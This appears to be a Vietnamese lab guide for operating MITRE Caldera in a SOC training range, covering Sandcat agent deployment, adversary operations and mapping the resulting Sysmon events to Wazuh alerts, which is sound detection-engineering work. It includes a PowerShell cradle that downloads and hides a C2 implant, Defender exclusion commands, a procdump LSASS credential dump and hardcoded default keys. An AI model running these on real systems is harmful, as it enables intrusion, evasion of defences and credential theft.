# Caldera Guide — SOCBench

> Hướng dẫn sử dụng MITRE Caldera trong lab SOCBench: từ login UI, deploy agent, chạy adversary, cho đến đọc log và map sang Wazuh alert. Áp dụng cho red-team workflow trong session training.
>
> Setup ban đầu (cài Caldera, expose port 8888) đã làm tự động bởi role [ansible/roles/kali-attacker/tasks/main.yml](../ansible/roles/kali-attacker/tasks/main.yml). File này chỉ cover **vận hành** sau khi `vagrant up` xong.
>
> Nếu chỉ cần URL + cred: xem [USER-GUIDE.md §2.2](USER-GUIDE.md#22-caldera-ui-http19216856308888). Nếu lab chưa lên: xem [INSTALL.md](INSTALL.md).

---

## 0. Caldera trong SOCBench làm gì

Caldera đóng vai trò **C2 server giả lập** trên `kali-attacker` (192.168.56.30). Trong lab này nó được dùng cho hai mục đích:

1. **Test detection chain end-to-end** — chạy adversary trên agent thật (Sandcat trên `win-ep-01`), sinh process/network event → Sysmon → Wazuh agent → manager → alert. So sánh với detection từ Atomic Red Team (chạy trực tiếp qua WinRM).
2. **Inject loại `method: caldera`** trong [scripts/injects/session-*.yml](../scripts/injects/session-001.yml) — orchestrator [scripts/run-session.py:82-117](../scripts/run-session.py#L82-L117) gọi `POST /api/v2/operations` để trigger adversary đã chuẩn bị sẵn.

> Hai session bundled hiện tại (`session-001`, `session-002`) **không** dùng `method: caldera` — chúng chạy qua Atomic Red Team + admin-lookalike script. `method: caldera` là extension point: muốn dùng phải tự định nghĩa adversary trong UI trước, lấy `adversary_id`, rồi viết inject.

---

## 1. Khởi động — service lifecycle

Caldera được cài ở `/opt/caldera`, chạy headless qua systemd unit `caldera.service` (định nghĩa ở [ansible/roles/kali-attacker/tasks/main.yml:46-63](../ansible/roles/kali-attacker/tasks/main.yml#L46-L63)).

```bash
# SSH vào Kali
vagrant ssh kali-attacker

# Trạng thái
sudo systemctl status caldera

# Restart (vd. sau khi sửa /opt/caldera/conf/default.yml)
sudo systemctl restart caldera

# Xem log realtime
sudo journalctl -u caldera -f

# Xem log từ thời điểm boot hiện tại
sudo journalctl -u caldera -b

# Xem log 10 phút gần nhất
sudo journalctl -u caldera --since "10 minutes ago"
```

**Service args (đã hardcode trong unit):**

```
ExecStart=/opt/caldera/venv/bin/python3 server.py --insecure
WorkingDirectory=/opt/caldera
User=root
```

`--insecure` mode bật default API key + bind 0.0.0.0:8888. **Không bao giờ đổi sang non-insecure trong lab này** vì credentials được hardcode khắp nơi (run-session.py, scripts khác).

---

## 2. Login UI — bước đầu

URL trực tiếp từ host: <http://192.168.56.30:8888> — qua port-forward: <http://localhost:8888>.

| Account | User | Password | Khi nào dùng |
|---|---|---|---|
| Red team | `red` | `admin` | Tạo adversary, chạy operation, deploy agent |
| Blue team | `blue` | `admin` | Xem operation từ góc defender (chỉ read-only đa phần) |

Login với `red/admin` → landing page là **Campaigns → Operations**.

**Sidebar chính:**

| Mục | Dùng để | Ghi chú |
|---|---|---|
| **Campaigns → Agents** | Liệt kê Sandcat agent đã beacon về | Sau khi deploy ở §3, agent xuất hiện ở đây |
| **Campaigns → Adversaries** | Catalog adversary có sẵn | Filter theo plugin (atomic, stockpile, ...) |
| **Campaigns → Operations** | Tạo + chạy operation | Operation = adversary × agent group |
| **Campaigns → Abilities** | Browse từng ability rời lẻ | Mỗi ability map 1 MITRE technique |
| **Plugins → Atomic** | Atomic Red Team tests imported vào Caldera | Trùng tên với ART nhưng schedule qua Caldera |
| **Advanced → Sources / Facts** | Dữ liệu seed cho ability | Vd. fact `host.user.name` để reuse |

> Khi UI load chậm hoặc trắng trang: kiểm tra `journalctl -u caldera -f` xem Magma frontend có lỗi không. Magma được build sẵn bởi Ansible vào `/opt/caldera/plugins/magma/dist/` — nếu thư mục này trống, role chưa chạy xong, retry `make deploy`.

---

## 3. Deploy Sandcat agent lên `win-ep-01`

Sandcat (codename `54ndc47`) là agent default của Caldera, viết bằng Go, thường compiled on-demand bởi server. Quy trình deploy:

### 3.1. Lấy command download từ UI

1. Sidebar → **Campaigns → Agents** → click **Deploy an agent** (nút trên cùng).
2. Chọn:
   - **Agent:** Sandcat
   - **Platform:** windows
   - **App.contact.http:** `http://192.168.56.30:8888` (giữ default — UI tự fill từ `default.yml`)
3. UI sẽ hiển thị PowerShell snippet kiểu:

```powershell
$server="http://192.168.56.30:8888";
$url="$server/file/download";
$wc=New-Object System.Net.WebClient;
$wc.Headers.add("platform","windows");
$wc.Headers.add("file","sandcat.go");
$output="C:\Users\Public\sandcat.exe";
$wc.DownloadFile($url,$output);
Start-Process -FilePath C:\Users\Public\sandcat.exe -ArgumentList "-server $server -group red" -WindowStyle hidden;
```

### 3.2. Chạy snippet trên `win-ep-01`

Cách 1 — qua WinRM (từ Kali):

```bash
# Trong Kali, từ /vagrant
ansible win-ep-01 -m win_shell -a '<paste snippet trên>'
```

Cách 2 — qua RDP/console: paste snippet vào PowerShell trên Windows endpoint.

> **Cảnh báo Defender:** `win-ep-01` là Windows 10 với Defender còn enable. Sandcat sẽ bị quarantine ngay lúc download. Trước khi deploy:
>
> ```powershell
> Add-MpPreference -ExclusionPath "C:\Users\Public\"
> Add-MpPreference -ExclusionProcess "sandcat.exe"
> ```
>
> Nếu skip bước này, agent không bao giờ beacon — và đó **không** phải bug Caldera.

### 3.3. Verify agent đã beacon

Quay lại UI → **Campaigns → Agents** → sau ~10 giây phải thấy 1 row:

```
paw       group   host         platform   contact   last_seen
abc12d    red     WIN-EP-01    windows    HTTP      2s ago
```

`paw` là agent ID Caldera tự sinh — ghi lại để dùng cho operation.

CLI alternative để verify:

```bash
# Trên Kali, query REST API
curl -s -H "KEY: ADMIN123" http://127.0.0.1:8888/api/v2/agents | jq '.[] | {paw, host, group, last_seen}'
```

---

## 4. Adversary và Operation — chạy attack

### 4.1. Tạo adversary nhanh từ ability có sẵn

1. Sidebar → **Campaigns → Adversaries** → **+** (new adversary).
2. Đặt **Name** (vd. `lab-discovery-001`) và **Description**.
3. Trong tab **Add Ability**, search ability theo MITRE ID hoặc keyword. Vd:
   - `T1082` → System Information Discovery
   - `T1033` → System Owner/User Discovery
4. Click ability → chọn variant (Windows + cmd/powershell) → **Add**.
5. **Save** adversary. URL sẽ thành `/campaigns/profiles/<adversary_id>` — copy `adversary_id` (UUID) để dùng trong inject.

### 4.2. Chạy operation từ UI

1. Sidebar → **Campaigns → Operations** → **+** (new operation).
2. Điền:
   - **Name:** vd. `op-lab-discovery-001`
   - **Adversary:** chọn adversary vừa tạo
   - **Group:** `red` (group default của Sandcat agent đã deploy)
   - **Planner:** `atomic` (chạy ability theo thứ tự — phù hợp lab; xem §6 cho planner khác)
   - **Source:** `basic`
   - **Auto-close:** ✓ (operation tự kết thúc khi ability chạy xong)
3. **Start**.

### 4.3. Chạy operation từ REST API (programmatic)

Đây chính là path mà [scripts/run-session.py:89-114](../scripts/run-session.py#L89-L114) dùng khi inject có `method: caldera`. Test thủ công:

```bash
# Trên Kali
ADV_ID="<paste adversary_id>"
curl -s -X POST http://127.0.0.1:8888/api/v2/operations \
  -H "KEY: ADMIN123" \
  -H "Content-Type: application/json" \
  -d "{
    \"name\": \"manual-test-$(date +%s)\",
    \"adversary\": {\"adversary_id\": \"$ADV_ID\"},
    \"planner\": {\"id\": \"atomic\"},
    \"source\": {\"id\": \"basic\"},
    \"group\": \"red\",
    \"auto_close\": true,
    \"state\": \"running\"
  }" | jq .
```

Response có `id` của operation — giữ lại để query report.

### 4.4. Sample inject dùng `method: caldera`

Thêm vào `scripts/injects/session-XXX.yml`:

```yaml
- id: INJ-CALD-001
  type: TP
  delay_min: 25
  method: caldera
  adversary_id: "f7a8e290-1234-4abc-8def-1234567890ab"   # paste từ §4.1
  host: win-ep-01
  technique: T1082
  description: "System Information Discovery via Caldera"
  expected_iocs: ["systeminfo.exe", "hostname"]
  expected_alerts: ["Sysmon EID 1"]
  difficulty: easy
  rationale: |
    Caldera Sandcat agent thực thi systeminfo / hostname.
    Khác với Atomic test direct: parent process là sandcat.exe,
    không phải powershell.exe trực tiếp → Wazuh sẽ thấy
    process tree khác.
```

Chạy session bình thường:

```bash
make session SESSION_ID=003
```

Orchestrator sẽ gọi `start_operation()` với `adversary_id` ở `delay_min: 25`.

---

## 5. Log — xem ở đâu, parse thế nào

Caldera có **4 source log riêng biệt**, mỗi source có format và mục đích khác. Phần này quan trọng nhất khi debug hoặc reverse engineer xem alert đến từ đâu.

### 5.1. Service log (journald) — Caldera server stdout/stderr

```bash
# Realtime
sudo journalctl -u caldera -f

# Last 200 line
sudo journalctl -u caldera -n 200 --no-pager

# Lọc theo level (Caldera log dùng python logging format)
sudo journalctl -u caldera --since "1 hour ago" | grep -E "ERROR|WARNING"
```

**Format mẫu:**

```
2026-05-09 14:22:18 INFO server         Starting caldera server at http://0.0.0.0:8888
2026-05-09 14:22:18 INFO server         Caldera server is now serving HTTP on port 8888
2026-05-09 14:22:21 INFO contact_http   New beacon from agent abc12d (WIN-EP-01) — paw=abc12d
2026-05-09 14:23:05 INFO operation      [op-test-1715257385] starting
2026-05-09 14:23:05 INFO atomic_planner [op-test-1715257385] executing T1082 (System Information Discovery) on agent abc12d
2026-05-09 14:23:08 INFO operation      [op-test-1715257385] ability 5fc4dad...  finished, status=0
2026-05-09 14:23:08 INFO operation      [op-test-1715257385] state=finished
```

**Field cần biết:**

| Field | Ý nghĩa |
|---|---|
| `contact_http` | HTTP beacon channel — agent check-in |
| `operation` | Operation lifecycle event |
| `atomic_planner` | Planner đang dispatch ability nào |
| `paw` | Agent identifier (sticky theo agent install) |
| `status=0` | Exit code của ability trên agent (0 = OK, ≠ 0 = failed) |

> Caldera version `master` (Ansible role pin `version: master`) → log format có thể đổi giữa các commit. Nếu log không khớp template trên, dùng pattern `INFO|WARNING|ERROR` để bám.

### 5.2. Operation report (file trên disk) — kết quả ability đầy đủ

Mỗi operation, sau khi kết thúc, được serialize vào:

```
/opt/caldera/data/results/<operation_name>.json
```

(Tham khảo lại path đúng cho version đang chạy bằng `find /opt/caldera/data -name '*.json' -newer /tmp -mmin -10` ngay sau 1 operation chạy xong.)

Lấy report qua API thì chính xác hơn:

```bash
OP_ID="<operation_id>"
curl -s -H "KEY: ADMIN123" \
  "http://127.0.0.1:8888/api/v2/operations/$OP_ID/report" \
  -o /tmp/op-report.json
jq '.steps[] | {ability: .ability_metadata.name, status, output: .output[:200]}' /tmp/op-report.json
```

**Output mẫu:**

```json
{
  "ability": "System Information Discovery",
  "status": 0,
  "output": "Host Name:                 WIN-EP-01\r\nOS Name:                   Microsoft Windows 10..."
}
```

Field `output` chứa stdout của ability — xác minh được command thực sự chạy gì trên endpoint.

### 5.3. Agent beacon log — trên endpoint

Sandcat trên `win-ep-01` không tự log ra file (nó là implant — bằng design không leave trace). Để xem nó làm gì, dùng **Sysmon** trên endpoint:

```powershell
# RDP vào win-ep-01 hoặc qua WinRM
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50 |
  Where-Object { $_.Message -match "sandcat" } |
  Select-Object TimeCreated, Id, @{N='Image';E={ ($_.Properties[4].Value) }} |
  Format-Table -AutoSize
```

Mỗi lần Sandcat:
- **Beacon HTTP** → Sysmon EID 3 (Network connection) tới `192.168.56.30:8888`
- **Spawn child process** để chạy ability → Sysmon EID 1 (Process Create), parent = `sandcat.exe`

### 5.4. REST API access log

Mặc định Caldera log mọi request POST/PUT vào journal cùng service log. Filter:

```bash
sudo journalctl -u caldera --since "10 minutes ago" | grep -iE "POST|PUT|DELETE"
```

Để kiểm tra xem `run-session.py` đã thực sự gọi API:

```bash
sudo journalctl -u caldera -f | grep operations
```

Trong terminal khác, chạy `make session SESSION_ID=...` — sẽ thấy line `POST /api/v2/operations` xuất hiện realtime.

---

## 6. Map Caldera operation → Wazuh alert (worked example)

Phần này walk-through 1 operation thật từ lúc `Start` đến lúc analyst thấy alert trên Wazuh Dashboard.

**Setup:**
- Adversary có 1 ability duy nhất: T1082 (System Information Discovery, variant `cmd /c systeminfo`)
- Agent `abc12d` đã beacon, group `red`

**Step 1 — Trigger operation (UI hoặc API):**

```bash
curl -s -X POST http://127.0.0.1:8888/api/v2/operations \
  -H "KEY: ADMIN123" -H "Content-Type: application/json" \
  -d '{"name":"demo-T1082","adversary":{"adversary_id":"<id>"},
       "planner":{"id":"atomic"},"source":{"id":"basic"},
       "group":"red","auto_close":true,"state":"running"}' | jq .
```

**Step 2 — Caldera service log (Kali):**

```
14:30:01 INFO operation      [demo-T1082] starting
14:30:01 INFO atomic_planner [demo-T1082] dispatching T1082 to abc12d
14:30:02 INFO contact_http   abc12d returned beacon (1 instructions queued)
14:30:05 INFO operation      [demo-T1082] step 1/1 finished status=0
14:30:05 INFO operation      [demo-T1082] state=finished
```

**Step 3 — Sysmon trên `win-ep-01`** (Event Viewer → Sysmon → Operational):

```
Event ID 1 (Process Create)
  ParentImage:    C:\Users\Public\sandcat.exe
  Image:          C:\Windows\System32\cmd.exe
  CommandLine:    cmd /c systeminfo
  User:           WIN-EP-01\vagrant

Event ID 1 (Process Create)
  ParentImage:    C:\Windows\System32\cmd.exe
  Image:          C:\Windows\System32\systeminfo.exe
  CommandLine:    systeminfo
```

**Step 4 — Wazuh agent forward Sysmon channel** (`C:\Program Files (x86)\ossec-agent\ossec.log`):

```
2026/05/09 14:30:05 ossec-agent: INFO: Reading 'Microsoft-Windows-Sysmon/Operational' events.
```

**Step 5 — Wazuh manager alerts.json** (trên `wazuh-aio`):

```bash
vagrant ssh wazuh-aio
sudo grep -A2 "systeminfo" /var/ossec/logs/alerts/alerts.json | tail -20
```

Output mẫu:

```json
{
  "timestamp": "2026-05-09T14:30:06.123+0000",
  "rule": {
    "id": "61603",
    "level": 3,
    "description": "Sysmon - Event 1: Process creation systeminfo.exe",
    "mitre": {"id": ["T1082"], "tactic": ["Discovery"]}
  },
  "agent": {"name": "win-ep-01", "ip": "192.168.56.20"},
  "data": {
    "win": {
      "eventdata": {
        "image": "C:\\\\Windows\\\\System32\\\\systeminfo.exe",
        "parentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe",
        "commandLine": "systeminfo"
      }
    }
  }
}
```

**Step 6 — Dashboard:** Wazuh UI → *Threat Hunting → Security events* → filter `agent.name: win-ep-01 AND rule.mitre.id: T1082` → thấy alert vừa rồi với timestamp khớp Caldera log.

> **Distinguishing trait so với Atomic Red Team:** với `method: caldera`, `parentImage` chain là `sandcat.exe → cmd.exe → systeminfo.exe`. Với `method: atomic` (qua WinRM), chain là `wsmprovhost.exe → powershell.exe → cmd.exe → systeminfo.exe`. Khi viết Wazuh custom rules ([wazuh-config/](../wazuh-config/)), phải lường trước cả hai parent pattern nếu muốn rule fire cho cả hai delivery method.

---

## 7. Worked examples — common adversary patterns

Mỗi example dưới đây gồm: ability sequence + log Kali + log Sysmon + alert Wazuh kỳ vọng. Dùng làm template để build session inject.

### 7.1. Discovery chain (T1082 + T1033 + T1016)

Ability sequence trong adversary:

| # | MITRE | Ability name | Cmd |
|---|---|---|---|
| 1 | T1082 | System Information Discovery | `systeminfo` |
| 2 | T1033 | System Owner/User Discovery | `whoami` |
| 3 | T1016 | System Network Configuration | `ipconfig /all` |

**Caldera log expected:**

```
14:35:01 INFO atomic_planner [demo-discovery] dispatching T1082 to abc12d  status=0
14:35:04 INFO atomic_planner [demo-discovery] dispatching T1033 to abc12d  status=0
14:35:07 INFO atomic_planner [demo-discovery] dispatching T1016 to abc12d  status=0
14:35:07 INFO operation      [demo-discovery] state=finished
```

**Sysmon EID 1 expected:** 3 process create với parent = `sandcat.exe`, image = `systeminfo.exe` / `whoami.exe` / `ipconfig.exe`.

**Wazuh alert** (nếu rules default không cover discovery, các event này có thể chỉ ở level 1-3 — sẽ KHÔNG hiện trong Security Events nếu min_level filter là 7+). Để bắt: thêm rule custom hoặc giảm threshold.

### 7.2. Credential dumping qua sandcat (T1003.001)

Caldera có ability `b8651d2c-a3bf-4f73-bd76-a5dbb46d5db1` (Procdump LSASS) — yêu cầu file `procdump.exe` đã có sẵn trên target.

Ability sẽ chạy:
```
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

**Sysmon EID 10 (Process Access) expected:** `SourceImage = procdump.exe`, `TargetImage = lsass.exe`, `GrantedAccess = 0x1010` hoặc `0x1438`.

**Wazuh rule expected:** rule custom `100101` ở [wazuh-config/local_rules.xml](../wazuh-config/local_rules.xml) (xem session-001 INJ-008 để confirm rule ID đúng version đang chạy).

> Nếu chưa có procdump trên endpoint: ability fail với `status=1` và Caldera log `command not found`. Phải pre-stage binary qua Ansible task hoặc dùng atomic variant `comsvcs.dll` thay (Atomic test 1 cho T1003.001 — xem [scripts/injects/session-001.yml:158-174](../scripts/injects/session-001.yml#L158-L174)).

### 7.3. Lateral movement qua WMI (T1047)

Ability `c0da588f-79f0-4263-8998-7496b1a40596` (Local Account Discovery via WMI):

```
wmic useraccount get name
```

**Sysmon EID 1:** `Image = wmic.exe`, `ParentImage = sandcat.exe`.

**Wazuh:** thường không có alert built-in → so sánh được với inject FP type `wmi-query` ở [admin-lookalike.ps1](../ansible/roles/windows-endpoint/files/admin-lookalike.ps1) (read-only WMI query, signed binary, parent = explorer.exe).

---

## 8. Cleanup giữa session

Sandcat agent persist qua `make reset` nếu nó không thuộc snapshot baseline. Quy trình clean:

```bash
# Trên Kali
# 1. Kill operations đang chạy
curl -s -X DELETE -H "KEY: ADMIN123" \
  http://127.0.0.1:8888/api/v2/operations  # xoá tất cả

# 2. Remove agent record
curl -s -X DELETE -H "KEY: ADMIN123" \
  "http://127.0.0.1:8888/api/v2/agents/<paw>"

# 3. Trên win-ep-01 — kill sandcat process + xoá file
# (qua WinRM hoặc RDP)
Stop-Process -Name sandcat -Force -ErrorAction SilentlyContinue
Remove-Item C:\Users\Public\sandcat.exe -Force -ErrorAction SilentlyContinue
```

Tốt hơn: include `sandcat.exe` cleanup vào snapshot baseline. Workflow:

```bash
# Trên host
vagrant snapshot delete win-ep-01 clean-baseline
# Verify endpoint sạch (không sandcat, không artifact)
make snapshot                                  # tạo lại baseline
```

---

## 9. Troubleshooting

### 9.1. UI 8888 không lên

```bash
vagrant ssh kali-attacker
sudo systemctl status caldera
sudo journalctl -u caldera -n 100 --no-pager
```

**Common causes:**

| Symptom trong log | Nguyên nhân | Fix |
|---|---|---|
| `ModuleNotFoundError: No module named 'aiohttp'` | venv chưa cài deps | `cd /opt/caldera && venv/bin/pip install -r requirements.txt` |
| `OSError: [Errno 98] Address already in use` | port 8888 bị chiếm | `sudo lsof -i :8888` → kill process cũ |
| `FileNotFoundError: ...plugins/magma/dist/...` | npm build chưa chạy | `cd /opt/caldera/plugins/magma && npm install && npm run build` |
| Service start nhưng UI trắng trang | Magma frontend lỗi | F12 trong browser → Console tab xem JS error |

### 9.2. Agent không beacon (UI Agents tab trống)

Đi từ ngoài vào trong:

```bash
# 1. Network reachability từ win-ep-01 → Caldera
# Trong Kali, từ /vagrant
ansible win-ep-01 -m win_shell -a 'Test-NetConnection 192.168.56.30 -Port 8888'

# 2. Sandcat process còn sống trên endpoint?
ansible win-ep-01 -m win_shell -a 'Get-Process sandcat -ErrorAction SilentlyContinue'

# 3. Defender quarantine?
ansible win-ep-01 -m win_shell -a 'Get-MpThreatDetection | Select-Object -First 5'

# 4. Caldera nhận POST từ agent không?
sudo journalctl -u caldera -f | grep contact_http
# Beacon mỗi ~5s — không thấy line nào trong 30s = agent không reach được server
```

**Fix theo case:**

- Test-NetConnection fail → kiểm tra firewall trên Kali: `sudo iptables -L -n | grep 8888`. Caldera bind 0.0.0.0 nên thường không phải vấn đề iptables — hay gặp hơn là route/host-only adapter.
- Sandcat process không tồn tại → Defender đã kill. Apply exclusion ở §3.2 rồi re-deploy.
- Defender có detection → exclude path + redeploy. Lab này **không** dùng Defender như layer detection — tất cả detection đi qua Sysmon → Wazuh.

### 9.3. Operation chạy nhưng không có ability nào execute

Caldera log có `state=finished` nhưng không có `dispatching ...`:

- Adversary không có ability nào (UI → adversary detail → check). Hay gặp khi save adversary mà chưa Add ability.
- Source/planner không match. Stick với `source: basic` + `planner: atomic` cho lab — đây là combo Ansible role đã chuẩn bị.
- Agent group mismatch. Operation set `group: red` nhưng Sandcat deploy với `-group blue` → planner skip vì không có agent eligible. Verify ở §3.3.

### 9.4. REST API trả về 401 / 403

```bash
curl -v -H "KEY: ADMIN123" http://127.0.0.1:8888/api/v2/agents
```

- 401 → API key sai. Kiểm tra key thật:
  ```bash
  grep -E "api_key" /opt/caldera/conf/default.yml
  ```
  Default trong `--insecure` mode là `ADMIN123` cho cả red và blue. Nếu khác → user/admin đã thay đổi `default.yml` → restore hoặc dùng key mới.
- 403 → key đúng nhưng endpoint cần permission cao hơn (vd. delete operation). Dùng `api_key_red` (có trong config) thay cho key mặc định.

### 9.5. `run-session.py` báo "Caldera operation error"

Mở verbose ở [scripts/run-session.py:101-117](../scripts/run-session.py#L101-L117):

```bash
# Trong Kali, từ /vagrant
python3 -c "
import requests
r = requests.post(
  'http://192.168.56.30:8888/api/v2/operations',
  headers={'KEY':'ADMIN123','Content-Type':'application/json'},
  json={'name':'manual','adversary':{'adversary_id':'<paste>'},
        'planner':{'id':'atomic'},'source':{'id':'basic'},
        'group':'red','auto_close':True,'state':'running'},
  timeout=30
)
print(r.status_code, r.text)
"
```

Nếu `400 Bad Request` → payload field thiếu/sai. Caldera version `master` đôi khi đổi schema — cross-check với `/api/v2/operations` GET (xem operation đã có dùng schema gì).

---

## 10. Bảo mật — bắt buộc đọc trước khi expose

| Quy tắc | Tại sao |
|---|---|
| **Không expose 8888 ra public IP / internet** | `--insecure` mode = default API key + no auth wall. Anyone reach được port = full RCE qua ability dispatch. |
| **Không reuse API key sang môi trường thật** | `ADMIN123` là literal hardcode trong nhiều script SOCBench. Nếu đã dùng, coi như compromise. |
| **Không enable Caldera trên VM nào ngoài `kali-attacker`** | Network segmentation: chỉ `kali-attacker` được phép C2. Các endpoint chỉ là target. |
| **Snapshot endpoint trước khi deploy Sandcat lần đầu** | Sandcat persist mặc định không có uninstall clean — restore snapshot là cách rẻ nhất. |
| **Defender exclusion là FOR LAB ONLY** | Exclusion ở §3.2 tắt protection vĩnh viễn cho path đó. Không apply pattern này lên máy thật. |

---

## 11. Tham chiếu nhanh

| Câu hỏi | Trả lời / nơi tra |
|---|---|
| URL UI? | <http://192.168.56.30:8888> (host) hoặc <http://localhost:8888> (port-forward) |
| Login? | `red` / `admin` (red team), `blue` / `admin` (blue team) |
| API key? | `ADMIN123` mặc định — verify: `grep api_key /opt/caldera/conf/default.yml` trên Kali |
| Service status / restart? | `sudo systemctl status caldera` / `sudo systemctl restart caldera` |
| Service log realtime? | `sudo journalctl -u caldera -f` |
| Operation report? | `GET /api/v2/operations/<id>/report` hoặc `/opt/caldera/data/results/<name>.json` |
| Caldera version pin? | `master` (latest) — định nghĩa ở [ansible/roles/kali-attacker/tasks/main.yml:20](../ansible/roles/kali-attacker/tasks/main.yml#L20) |
| Sandcat compile location? | Caldera tự cross-compile khi agent download — không cần build sẵn |
| Method `caldera` trong inject yml? | [scripts/injects/session-001.yml](../scripts/injects/session-001.yml) chưa dùng — xem §4.4 cho template |
| Doc upstream? | <https://caldera.readthedocs.io/> (lưu ý: docs đôi khi lag so với `master`) |
